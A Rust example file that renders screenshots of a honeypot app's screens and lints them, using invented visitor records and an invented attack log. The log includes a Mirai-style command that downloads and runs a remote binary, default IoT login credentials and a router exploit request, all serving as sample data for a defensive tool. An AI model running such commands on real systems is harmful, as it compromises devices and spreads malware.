//! Honeypot's real pages into mockups/, on three screens, with people who
//! came by yesterday and today. Nothing leaves this machine.
//!
//!     cargo run --example mockups

use gh0st_app::testing::Driver;
use honeypot::app::{Home, Shared};
use honeypot::engine::{Env, Now};
use std::path::{Path, PathBuf};
use std::rc::Rc;

const SCREENS: [(i32, i32); 4] = [(320, 170), (320, 240), (640, 360), (480, 480)];

/// 14:32 on a day in December, wherever this runs.
fn now() -> u64 {
    // SAFETY: an all-zero tm is valid; mktime reads and fixes it.
    unsafe {
        let mut tm: libc::tm = std::mem::zeroed();
        (tm.tm_year, tm.tm_mon, tm.tm_mday) = (126, 11, 22);
        (tm.tm_hour, tm.tm_min, tm.tm_isdst) = (14, 32, -1);
        libc::mktime(&raw mut tm) as u64
    }
}

fn people(now: u64) -> String {
    let person = |key: &str, rest: &str, ago: u64| {
        format!(
            r#"{{"key":"{key}","first":{},"last":{},{rest}}}"#,
            now - ago - 900,
            now - ago
        )
    };
    let all = [
        person(
            "2857be010203",
            r#""ip":"192.168.1.37","mac":"28:57:be:01:02:03","maker":"Hangzhou Hikvision","name":"Living-room camera","system":"Linux or Android","weight":"alarm","ports":[23,22,3306,80,445],"did":{"visits":9,"logins":214,"scanned":1000,"commands":4,"inside":true},"busy":BUSY"#,
            120,
        ),
        person(
            "a45e60112233",
            r#""ip":"192.168.1.52","mac":"a4:5e:60:11:22:33","maker":"Apple","net_name":"Annas-MacBook","system":"Apple","weight":"look","ports":[445],"did":{"visits":1}"#,
            8000,
        ),
        person(
            "001788445566",
            r#""ip":"192.168.1.20","mac":"00:17:88:44:55:66","maker":"Philips Lighting","weight":"look","did":{}"#,
            90_000,
        ),
        person(
            "203-0-113-9",
            r#""ip":"203.0.113.9","outside":true,"trusted":true,"weight":"alarm","ports":[80],"did":{"visits":3,"attacks":2}"#,
            200_000,
        ),
    ];
    format!("[{}]", all.join(",")).replace("BUSY", &activity(now))
}

fn log(now: u64) -> String {
    [
        (900, 0, r#""kind":"scan","ports":[21,22,23,25,53,80,110,139,143,443,445,993,1433,3306,3389,5432],"count":1000,"tool":"nmap","seconds":21"#),
        (600, 23, r#""kind":"visit""#),
        (580, 23, r#""kind":"login","user":"root","password":"xc3511""#),
        (570, 23, r#""kind":"login","user":"admin","password":"admin","inside":true"#),
        (560, 23, r#""kind":"command","line":"cd /tmp; wget http://203.0.113.5/bins/mirai.mips -O x; chmod 777 x; ./x""#),
        (300, 3306, r#""kind":"query","text":"SHOW DATABASES""#),
        (121, 80, r#""kind":"attack","line":"GET /cgi-bin/luci/;stok=/locale?form=country","more":"Host: 192.168.1.9\nUser-Agent: Go-http-client/1.1\nAccept-Encoding: gzip""#),
        (120, 80, r#""kind":"raw","data":"GET /cgi-bin/luci/;stok=/locale?form=country HTTP/1.1\r\nHost: 192.168.1.9\r\n","seconds":1,"received":131,"sent":412"#),
    ]
    .iter()
    .map(|(ago, port, what)| {
        let from = if *port == 0 { "" } else { r#""from":"192.168.1.37:50412","# };
        format!(r#"{{"at":{},"port":{port},{from}{what}}}"#, now - ago) + "\n"
    })
    .collect()
}

/// Looks and alarms by half hour, with a bad afternoon.
fn activity(now: u64) -> String {
    let day = [
        (41, 1, 0),
        (33, 2, 0),
        (20, 1, 0),
        (19, 3, 0),
        (11, 1, 0),
        (6, 2, 1),
        (3, 4, 9),
        (2, 6, 40),
        (1, 8, 120),
        (0, 5, 44),
    ];
    let all: Vec<String> = day
        .iter()
        .map(|(ago, looks, alarms)| format!(r#""{}":[{looks},{alarms}]"#, now / 1800 - ago))
        .collect();
    format!("{{{}}}", all.join(","))
}

/// One scene: whether people came by, and the keys that lead to it.
struct Scene {
    name: &'static str,
    people: bool,
    keys: &'static str,
}

const fn scene(name: &'static str, people: bool, keys: &'static str) -> Scene {
    Scene { name, people, keys }
}

/// Settings opens on the name; services, SSH, the router and Telegram follow.
const SCENES: &[Scene] = &[
    scene("01-off", false, ""),
    scene("02-quiet", false, "enter"),
    scene("03-attacked", true, "enter"),
    scene("04-off-with-log", true, ""),
    scene("04-sweep", true, "enter\nmid"),
    scene("05-log", true, "5"),
    scene("06-log-empty", false, "5"),
    scene("07-log-bot", true, "7\nend\nenter\nconnected\nesc\nesc\n5"),
    scene("08-clear", true, "5\n7"),
    scene("09-attacker", true, "5\nenter"),
    scene("10-info", true, "5\nenter\n7"),
    scene(
        "11-info-end",
        true,
        "5\nenter\n7\ndown\ndown\ndown\ndown\ndown\ndown",
    ),
    scene("12-attacker-menu", true, "5\nenter\n8"),
    scene("13-attacker-name", true, "5\nenter\n6"),
    scene("14-delete", true, "5\nenter\ndelete"),
    scene("15-event-attack", true, "5\nenter\nenter"),
    scene("16-event-left", true, "5\nenter\ndown\nenter"),
    scene(
        "17-event-command",
        true,
        "5\nenter\ndown\ndown\ndown\nenter",
    ),
    scene("18-event-scan", true, "5\nenter\nend\nenter"),
    scene("20-settings", true, "7"),
    scene("21-name", true, "7\nenter"),
    scene("22-services", true, "7\ndown\nenter"),
    scene("23-custom", true, "7\ndown\nenter\nend\nenter"),
    scene("24-fake-ssh", true, "7\ndown\ndown\nenter"),
    scene("30-telegram", true, "7\nend\nenter"),
    scene("31-token", true, "7\nend\nenter\n6"),
    scene("32-pair", true, "7\nend\nenter\n6\ntoken"),
    scene("33-connected", true, "7\nend\nenter\nconnected"),
    scene(
        "34-disconnect",
        true,
        "7\nend\nenter\nconnected\ndown\nenter",
    ),
    scene("40-menu", true, "enter\n8"),
    scene("41-help", true, "help"),
    scene("42-no-helper", false, "enter"),
    scene("43-settings-warning", false, "enter\n7"),
    scene("50-paper-off", true, "palette Paper"),
    scene("51-paper-on", true, "enter\npalette Paper"),
    scene("45-no-network", true, "enter"),
    scene("44-warning", false, "enter\n7\nenter"),
];

fn build(scene: &Scene, (w, h): (i32, i32), root: &Path) -> Driver {
    let now = now();
    let dir = root.join(format!("{}-{w}x{h}", scene.name));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("log")).unwrap();
    if scene.people {
        std::fs::write(dir.join("people.json"), people(now)).unwrap();
        std::fs::write(dir.join("log/2857be010203.jsonl"), log(now)).unwrap();
    }
    let env = Env {
        helper: "/nowhere".into(),
        curl: format!("{}/tests/fake-curl.sh", env!("CARGO_MANIFEST_DIR")),
        sudo: "false".into(),
        nmcli: "false".into(),
        clock: Rc::new(move || Now {
            steady: 1000,
            wall: now,
        }),
        dir: Some(dir),
        any_port: true,
        ssh_is_up: Rc::new(|| false),
    };
    let hive = Shared::new(env).unwrap();
    hive.pose_on(
        match &scene.name[..2] {
            "45" => [0, 0, 0, 0].into(),
            _ => [192, 168, 1, 9].into(),
        },
        matches!(&scene.name[..2], "42" | "43" | "44"),
    );
    let mut d = Driver::sized(Home::new(hive.clone()), w, h);
    for k in scene.keys.lines() {
        if k == "connected" {
            hive.pose_bot(honeypot::telegram::Account {
                token: "123456789:AAFakeFakeFakeFakeFakeFakeFakeFake12".into(),
                chat: 42,
                bot: "my_honey_bot".into(),
                to: "Sam".into(),
            });
            d.pump(20).wait(10_000);
            continue;
        }
        if let Some(name) = k.strip_prefix("palette ") {
            d.palette(name);
            continue;
        }
        if k == "mid" {
            d.wait(400);
            continue;
        }
        if k == "token" {
            d.set_clipboard(b"123456789:AAFakeFakeFakeFakeFakeFakeFakeFake12");
            d.keys("ctrl+v\nenter").jobs(4000);
            continue;
        }
        d.keys(k).pump(5);
        // A list learns its length as it is drawn.
        d.frame();
    }
    d
}

fn each(mut f: impl FnMut(&Scene, (i32, i32), &mut Driver)) {
    let root = std::env::temp_dir().join(format!("honeypot-mockups-{}", std::process::id()));
    for scene in SCENES {
        for size in SCREENS {
            f(scene, size, &mut build(scene, size, &root));
        }
    }
    let _ = std::fs::remove_dir_all(&root);
}

#[cfg_attr(test, allow(dead_code))]
fn main() {
    let out = PathBuf::from("mockups");
    std::fs::create_dir_all(out.join("other")).unwrap();
    each(|scene, (w, h), d| {
        let path = if (w, h) == SCREENS[0] {
            out.join(format!("{}.png", scene.name))
        } else {
            out.join(format!("other/{}-{w}x{h}.png", scene.name))
        };
        d.save(&path).unwrap();
    });
    println!("wrote {}", out.display());
}

/// Every scene, on every screen, in every palette, under the design lint.
#[test]
fn every_scene_keeps_the_design_rules() {
    let mut found = Vec::new();
    each(|scene, size, d| {
        for p in gh0st_app::gfx::theme::PALETTES {
            d.palette(p.name);
            for f in d.lint() {
                found.push(format!("{} {size:?} {}: {f}", scene.name, p.name));
            }
        }
    });
    assert!(found.is_empty(), "{found:#?}");
}
